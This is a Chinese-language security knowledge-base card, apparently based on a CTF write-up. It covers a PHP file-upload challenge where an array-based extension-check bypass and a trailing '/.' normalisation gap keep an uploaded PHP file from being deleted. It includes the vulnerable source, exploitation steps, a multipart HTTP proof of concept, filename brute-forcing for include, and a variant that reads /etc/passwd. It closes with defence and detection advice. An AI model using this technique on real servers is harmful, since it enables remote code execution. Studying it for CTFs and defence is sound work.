---
id: web-php-file-inclusion-upload-unlink-trailing-dot-persist-bruteforce-include
title: 上传即 unlink 的 include 题：扩展名数组元素给 php/. 让 move_uploaded_file 归一化落盘 <rand>.php 而 unlink(<rand>.php/.) 失败留存，二次请求爆破 rand 文件名包含执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: upload-unlink-trailing-dot-normalization-persist-bruteforce-include
tags:
- php
- file-inclusion
- file-upload
- unlink
- path-normalization
- array-bypass
- brute-force
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1406
  verified_at: '2026-12-20T05:06:49+08:00'
  notes: 已对照原文与截图06/07核对：file[0]/file[2]/file[a]=php/. 数组错位过 end()/[count()-1] 校验、上传内容 @<?php phpinfo(); ?>、本地沙箱残留 380.php/587.php 均一致；原文仅述 '/.' 后缀绕过 unlink 并以本地 ls 证明留存，move_uploaded_file 归一化机制为援引关联卡的推断；100~999 爆破 include 收尾原文未附最终回显截图。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-upload-unlink-trailing-dot-persist-bruteforce-include/
draft: false
kb_aliases:
- unlink 尾部 /. 绕过
- move_uploaded_file 归一化 /. 而 unlink 不归一化
- end() 与 count()-1 数组错位扩展名校验
- 上传后 unlink 失败 文件留存
- rand(100,999) 文件名爆破 include
- 首行 @<?php 的 file() 校验
---

## 一句话结论

上传请求里先 `move_uploaded_file()` 落盘、再 `include($_POST['hehe'])`、最后 `unlink($new_name)` 的题：把覆盖文件名的 `$_POST['file']` 传成数组 `file[0]=php`、`file[2]=php`、`file[a]=php/.`，让 `end($filename)` 取到 `php/.` 而 `$filename[count($filename)-1]` 取到 `php` 两者不等过扩展名校验，`$new_name` 成为 `<rand>.php/.`；`move_uploaded_file` 会把尾部 `/.` 归一化，文件实际落盘为 `<rand>.php`，而 `unlink('<rand>.php/.')` 不做同样归一化、删除失败，上传的 PHP 文件留在沙箱；随后再发上传请求把 `hehe` 指向 `<沙箱>/<rand>.php` 并爆破 rand(100,999)，满足 `file($_)[0]` 前 6 字符为 `@<?php` 与 `strpos($_,$new_name)===false` 后 `include` 执行。

## 原理

- 题目流程（源码精简）：
  ```php
  $filename = !empty($_POST['file']) ? $_POST['file'] : $_FILES['file']['name'];
  if (!is_array($filename)) { $filename = explode('.', $filename); }
  $ext = end($filename);
  if($ext == $filename[count($filename) - 1]){ die("emmmm..."); }
  $new_name = (string)rand(100,999).".".$ext;
  move_uploaded_file($_FILES['file']['tmp_name'], $new_name);
  $_ = $_POST['hehe'];
  if(@substr(file($_)[0],0,6)==='@<?php' && strpos($_,$new_name)===false){ include($_); }
  unlink($new_name);
  ```
- 数组绕过扩展名校验：`$_POST['file']` 是数组时跳过 `explode`。`end()` 取“最后插入”的元素，`$filename[count($filename)-1]` 按数字下标取值。传 `file[0]=php`、`file[2]=php`、`file[a]=php/.`：`count=3` → `$filename[2]='php'`，`end()` 得最后插入的 `'php/.'`，两者不等 → 不 `die`；`$ext='php/.'`。
- 落盘与 unlink 的归一化差异（本卡核心）：`$new_name = rand(100,999).".php/."`（如 `380.php/.`）。`move_uploaded_file()` 会把目标路径尾部 `/.` 归一化，实际写入 `380.php`（参见关联卡 [[web-generic-file-upload-move-uploaded-file-trailing-dot]]，PHP ≤7.4 已知成立）；随后 `unlink("380.php/.")` 不会把尾部 `/.` 去掉，系统把 `380.php/.` 当成“进入普通文件 380.php 这个目录”而返回失败。于是文件以 `<rand>.php` 原样留存——原文本地测试 `ls` 沙箱目录可见 `380.php`、`587.php` 等残留文件。
- 为什么用“二次请求”再 include：include 条件要求 `hehe` 指向**首行以 `@<?php` 开头**的文件，且路径字符串不含**本次请求**生成的 `$new_name`。首次上传时随机名未知，且 `$new_name` 形如 `NNN.php/.` 带 `/.` 尾；所以先让文件留存，再在后续请求把 `hehe` 设为 `<沙箱>/<猜测名>.php`：新请求的 `$new_name` 是新的随机名并带 `/.` 后缀，不可能作为子串出现在 hehe 路径中，`strpos($_,$new_name)===false` 恒过；`file($_)[0]` 读到残留文件首行 `@<?php ...` 满足前 6 字符检查，`include($_)` 即执行上传载荷。
- 进入 include 分支的前提是 `$_FILES['file']['name']` 非空（否则走 `else highlight_file(__FILE__)`）——后续爆破请求也必须带文件段，并同样用 `file[]` 数组字段过 `die` 校验。
- 沙箱目录：源码里按 IP 的 `md5("icq".REMOTE_ADDR)` 被注释，改为固定串 `md5("icq")`，`$sandbox='/var/sandbox/'.$dir` 且 `chdir($sandbox)`，所有访问者同目录；随机名空间只有 100~999（900 个），可直接枚举。

## 触发条件

- 上传点把 `$_POST` 里的文件名（或其数组）交给 `end()` 与 `[count()-1]` 比较做扩展名校验，且对数组输入未直接拒绝（`is_array` 只是跳过 `explode`）。
- 保存名由 `rand(小范围)` + `.` + `$ext` 拼成；`move_uploaded_file()` 之后存在路径可控的 `include`（或其它文件操作）再 `unlink($new_name)`。
- `move_uploaded_file` 归一化尾部 `/.` 的行为存在（PHP ≤7.4 已知，见关联卡）；`unlink('<name>/.')` 失败的行为成立（POSIX/Linux）。
- include 目标文件 `file()` 首行以 `@<?php` 开头（上传内容首行写 `@<?php ...` 即可）；沙箱目录可知、随机名空间可枚举（100~999）。

## 利用步骤

1. 读源码确认流程与沙箱路径（`/var/sandbox/<md5(固定串)>`）。
2. 发送 multipart 上传：表单字段 `file[0]=php`、`file[2]=php`、`file[a]=php/.`，文件段 `name="file"`（filename 任意，如 `sky.php`）内容 `@<?php phpinfo(); ?>`；`hehe` 留空。`$ext` 为 `php/.`，落盘 `<沙箱>/<NNN>.php`，`unlink('<NNN>.php/.')` 失败留存。
3. 对 `NNN` 从 100 到 999 爆破：每个请求同样带文件段与上述 `file[...]` 字段（保证进入上传分支且不被 `die`），并设 `hehe=<沙箱>/<NNN>.php`。
4. 命中残留文件时 `include($_POST['hehe'])` 执行 `@<?php ...` 载荷，响应返回 PHP/命令输出即拿 flag。
5. （可选）已知某次留存文件名后也可直接发一次带文件段的请求包含；新请求随机名带 `/.`，`strpos($_ , $new_name)===false` 不会误伤。

## PoC

```http
POST / HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file[0]"

php
------X
Content-Disposition: form-data; name="file[2]"

php
------X
Content-Disposition: form-data; name="file[a]"

php/.
------X
Content-Disposition: form-data; name="file"; filename="sky.php"
Content-Type: text/plain

@<?php phpinfo(); ?>
------X
Content-Disposition: form-data; name="hehe"

------X--
```

```text
# 第二步：同样带 file[0]/file[2]/file[a] 数组字段与文件段（才能进上传分支过 die），只把 hehe 指向猜测的残留文件名
file[0]=php
file[2]=php
file[a]=php/.
hehe=/var/sandbox/<md5-of-fixed-string>/<NNN>.php     # NNN 枚举 100..999
```

（原文未贴最终 flag 响应截图，但给出本地落盘 `ls` 证明 `move_uploaded_file` 归一化 + `unlink` 失败留存，并给出“100~999 目录爆破包含即得 flag”的收尾思路。）

## 变体与关联

- 同场景另一绕法：`hehe=php://filter/string.strip_tags/resource=/etc/passwd` 让 `file()` 段错误使脚本在 unlink 前终止而留存，见 [[web-php-file-inclusion-upload-unlink-skip-strip-tags-crash-array-filename-bypass]]；本卡不依赖崩溃，靠 `move_uploaded_file` 归一化 `/.` 与 `unlink` 不归一化的差异。
- 归一化原语：[[web-generic-file-upload-move-uploaded-file-trailing-dot]]（move_uploaded_file 尾部 `/.`/`\.` 归一化 + 数组文件名绕过白名单）、[[web-generic-file-upload-null-byte-path-truncation]]（空字节截断保存路径）。
- 上传即删的其它绕过：[[web-php-file-inclusion-upload-then-unlink-race-include-webshell]]（条件竞争）、[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（quoted-printable 崩溃留存临时文件）。
- 变体：`\.` 尾部（Windows）；尾部 `/`、`/..` 等写法按平台测试；也可让 `file[a]` 的值带 `../` 让 `end()` 取到穿越路径片段；随机名空间大时可结合状态预测或用 `../`/`./` 让字面不同的 include 路径指向同一文件绕过 `strpos`。
- 边界：若 `unlink` 前做 `realpath`/规范化再删，或保存名完全由服务端随机且不可控，或上传目录不可 include/不可达，则不成立；`move_uploaded_file` 对尾部 `/.` 的归一化随 PHP 版本有差异，需实测。

## 检测与防御

- 防御：拒绝数组形式的文件名参数（`is_array($_POST['file'])` 直接失败）；保存文件名由服务端生成、不拼接用户数组；`unlink` 前先 `basename` 并规范化、判断 `is_file`；上传目录移出 include 路径并禁止脚本解析；include 路径白名单化而非用户可控。
- 检测：multipart 中出现 `file[...]` 数组字段且值含 `/`、`\`、`/.` 等路径字符；沙箱/上传目录出现未被 unlink 掉的随机名 `.php` 文件；同一来源对 `<沙箱>/1xx-9xx.php` 类路径的批量 `hehe` 探测（900 次量级）。
